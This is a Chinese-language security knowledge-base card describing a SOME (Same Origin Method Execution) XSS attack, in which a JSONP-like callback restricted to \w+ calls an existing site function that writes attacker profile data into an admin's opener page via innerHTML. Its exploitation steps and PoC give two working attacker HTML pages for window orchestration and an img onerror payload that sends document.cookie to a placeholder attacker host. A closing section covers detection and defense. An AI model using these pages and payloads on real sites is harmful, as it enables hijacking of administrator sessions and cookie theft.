---
id: web-generic-xss-some-limited-callback-existing-function-opener-innerhtml-xss
title: SOME 受限回调利用：类 JSONP 的 callback 只允许 \w+（不能写点号方法链）时改调站内既有无参函数，经 window.opener.document.innerHTML 把攻击者资料写进同源父页触发 XSS
type: scenario
domain: web
path: web/generic/xss
technique: some-word-only-callback-existing-function-opener-innerhtml-xss
tags:
- xss
- some
- jsonp
- window-opener
- callback
- innerhtml
- same-origin
- dom-xss
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1500
  verified_at: '2026-12-22T02:54:16+08:00'
  notes: 已对照原文核对：edit.php 的 callback 用 preg_match('/\w+/i') 取 \w+ 输出 <script>name();</script>；站内函数 UpdateProfile/RandomProfile/EditProfile 与 window.opener.document.getElementById(email/mess).innerHTML 赋值；SOME 1.html/2.html 窗口编排与 setTimeout 时序；message 字段 <img src="..." onerror=window.location.href='...?cookie='+document.cookie>，均与原文一致（原文 setTimeout(start_some(),1000) 笔误卡内写作 setTimeout(start_some,1000)）。id 中 some-limited-callback 为通用机制描述（SOME+仅 \w+ 的回调），非题名/源码函数名，无需泛化。占位域名已匿名化。dedup 与常规 SOME 点号链卡区分成立。
url: /docs/web/generic/xss/web-generic-xss-some-limited-callback-existing-function-opener-innerhtml-xss/
draft: false
kb_aliases:
- SOME 受限 callback 利用
- callback 只允许 \w+ 的 SOME
- 站内函数 window.opener innerHTML
- window.opener.document.innerHTML XSS
- JSONP callback 只能调已有函数
- SOME 调站内函数打 admin
---

## 一句话结论

当类 JSONP 端点只把 callback 里的 `\w+` 当函数名输出 `<script>name();</script>`（无法写 `window.opener.document...click` 这类点号方法链）时，可改用站内既有的无参函数作为动作：如 `RandomProfile()` 定时调用 `UpdateProfile()`，后者把当前页表单字段以 `window.opener.document.getElementById('...').innerHTML = ...` 写进父窗口；攻击者用自己的账号资料承载 XSS payload，再以 SOME 的窗口编排（先 `window.open` 子窗口，再把 opener 窗口导航到目标同源页）让管理员的父页面接收这次 innerHTML 写入，从而在管理员会话里执行脚本并带出 cookie。

## 原理

- **受限的类 JSONP 回调**：`edit.php?callback=<x>` 用 `preg_match("/\w+/i", $callback, $matches)` 只截取第一个 `\w+` 词，再输出 `<script><match>();</script>`。点号不在 `\w` 里，所以 `window.opener.document...click` 这类 SOME 常规方法链写不出来，只能调「站内已存在的、无参的全局函数」。
- **站内函数自带 opener 写 sink**：页面已有的三个函数里，`UpdateProfile()` 会读取本页 `user`/`email`/`mess` 输入字段，然后执行 `window.opener.document.getElementById("mess").innerHTML = "Message: " + message`（同理写 email）；`RandomProfile()` 用 `setTimeout('UpdateProfile()', 1000)` 延迟触发；`EditProfile()` 绑定回车键触发 `UpdateProfile()`。
- **资料字段进入 innerHTML**：`edit.php?...&user=<账号>` 会加载该账号的资料进表单；攻击者把自己的 message 字段写成 HTML/JS 载荷（如 `<img src="\" onerror=window.location.href='http://<攻击者>/?cookie='+document.cookie>`），一旦 `UpdateProfile()` 把该字段写到 `window.opener` 的 DOM，innerHTML 解析即触发 onerror 执行。
- **为什么必须用 SOME 的窗口编排**：`UpdateProfile()` 依赖 `window.opener`；直接打开 `edit.php` 时没有 opener 会报错。SOME（Same Origin Method Execution）做法：攻击页 `window.open` 打开第二个攻击页后，自己立刻 `location.replace` 到目标站同源页面（如 `user.php`）——子窗口的 `opener` 引用不变，但现在指向的窗口已加载目标源页面；子窗口延时 `location.replace` 到目标站 `edit.php?callback=RandomProfile&user=<攻击者账号>`。此时 `edit.php` 与 opener 页面同源，`UpdateProfile()` 就能合法读写 `window.opener.document`，把攻击者资料写进管理员自己的页面。
- **为什么是「自我 XSS 变管理员 XSS」**：攻击者原本只能修改自己的资料（self-XSS）；借管理员浏览器里「打开编辑子窗口 → 更新到父页面」的正常流程，由管理员自己的页面把攻击者资料以 innerHTML 写进管理员 DOM，等价于给管理员的会话注入了存储型 XSS。
- **时序**：`setTimeout` 控制导航先后（先让 2.html 打开，再让 1.html 跳到目标页；2.html 等待一段时间后再跳 edit.php），`RandomProfile` 内部 1 秒延时再读表单（此时页面已加载完攻击者资料）。

## 触发条件

- 存在只按 `\w+` 取函数名、并执行 `<script>name();</script>` 的类 JSONP 端点（不能写点号方法链）。
- 站内存在无参全局函数，其副作用会以 `window.opener.document...innerHTML = <用户可控数据>` 写入父窗口（本例 `UpdateProfile`，由 `RandomProfile` 延迟调用）。
- 攻击者可控资料字段（message 等）未做 HTML 转义即被写入 innerHTML。
- 受害者已登录目标站且会访问攻击者页面；允许弹出新窗口（或可换 iframe 编排）。
- 目标页与 opener 页同源（本例同为目标站页面）。

## 利用步骤

1. 分析类 JSONP 端点：确认 callback 只取 `\w+`；枚举页面可无参调用的既有函数（如 `RandomProfile`、`EditProfile`、`UpdateProfile`）。
2. 读页面 JS 找 opener 写 sink：`window.opener.document.getElementById(...).innerHTML = <来自本页表单/资料的值>`。
3. 注册/修改自己的资料，把 XSS payload 填进会被 innerHTML 写入的字段（message）。
4. 在攻击者服务器放 `1.html`：`window.open("2.html")` 后 `location.replace("http://<目标站>/user.php")`；放 `2.html`：延时 `location.replace("http://<目标站>/edit.php?callback=RandomProfile&user=<攻击者账号>")`。
5. 诱导管理员（或 bot）访问 `1.html`：子窗口加载 edit.php 并渲染攻击者资料 → `RandomProfile()` 1 秒后调 `UpdateProfile()` → 把 payload 以 innerHTML 写进管理员 opener 页面 → 脚本执行。
6. payload 把 `document.cookie` 拼到攻击者 URL 上跳转外带，拿到管理员 cookie。

## PoC

攻击者服务器 `1.html`（打开子窗口后把自己这个窗口导航到目标同源页）：

```html
<script>
    function start_some() {
        window.open("2.html");
        location.replace("http://<victim-host>/user.php");
    }
    setTimeout(start_some, 1000);
</script>
```

攻击者服务器 `2.html`（延时把子窗口导航到目标 edit.php，回调站内函数）：

```html
<script>
    function attack() {
        location.replace("http://<victim-host>/edit.php?callback=RandomProfile&user=<attacker_user>");
    }
    setTimeout(attack, 2000);
</script>
```

攻击者资料 message 字段里的 payload（原文以 `%2b` 形式出现，实际为 `+`）：

```html
<img src="\" onerror=window.location.href='http://<attacker-host>/?cookie='+document.cookie>
```

被调用的站内函数（原文示例）：

```javascript
function UpdateProfile(){
    var username = document.getElementById('user').value;
    var email = document.getElementById('email').value;
    var message = document.getElementById('mess').value;
    window.opener.document.getElementById("email").innerHTML="Email: "+email;
    window.opener.document.getElementById("mess").innerHTML="Message: "+message;
    window.close();
}
function RandomProfile(){ setTimeout('UpdateProfile()', 1000); }
```

## 变体与关联

- **常规 SOME（点号方法链）**：callback 可写任意点号链时，直接用 `window.opener.document...click` 调用目标页方法，见 `web-generic-xss-some-jsonp-callback-window-opener-method-execution`；本卡是它「回调只允许 `\w+`」时的补充路径：借站内既有函数完成动作。
- **document.write 分片变体**：`web-generic-xss-some-jsonp-callback-document-write-staging`。
- **opener 写 innerHTML 的 sink** 也可直接视作 DOM XSS 的「跨窗口写入」面；同源策略下只有 opener 与当前页同源才能读到 `document`。
- **边界**：callback 若改成白名单函数名（只放行无关函数）、站内没有带 opener 副作用的函数、资料字段做了 HTML 转义、或弹窗被拦且无法换 iframe 编排时，该链失效。

## 检测与防御

- **回调点**：不要按 `\w+` 截取任意函数名输出 `<script>name()</script>`；改为固定函数名映射或仅输出数据（JSON），并做内容安全编码。
- **前端**：避免 `window.opener.document...innerHTML = <用户可控内容>`；改用 `textContent`，或先对资料字段做 HTML 转义/白名单清洗；对 `window.opener` 写入前校验来源窗口与数据。
- **窗口关系**：敏感操作页可校验 `window.open` 的来源（如 `window.opener.location.origin` 白名单）或使用一次性 token 防跨窗口滥用。
- **检测**：页面 JS 出现 `window.opener.document` 赋值、资料里的 HTML 被写入父页后触发事件；跨窗口导航到 edit/回调页的异常序列；payload 中出现 `onerror=window.location.href=`、`?cookie=` 等特征；管理员 cookie 出现在外域请求 URL 中。
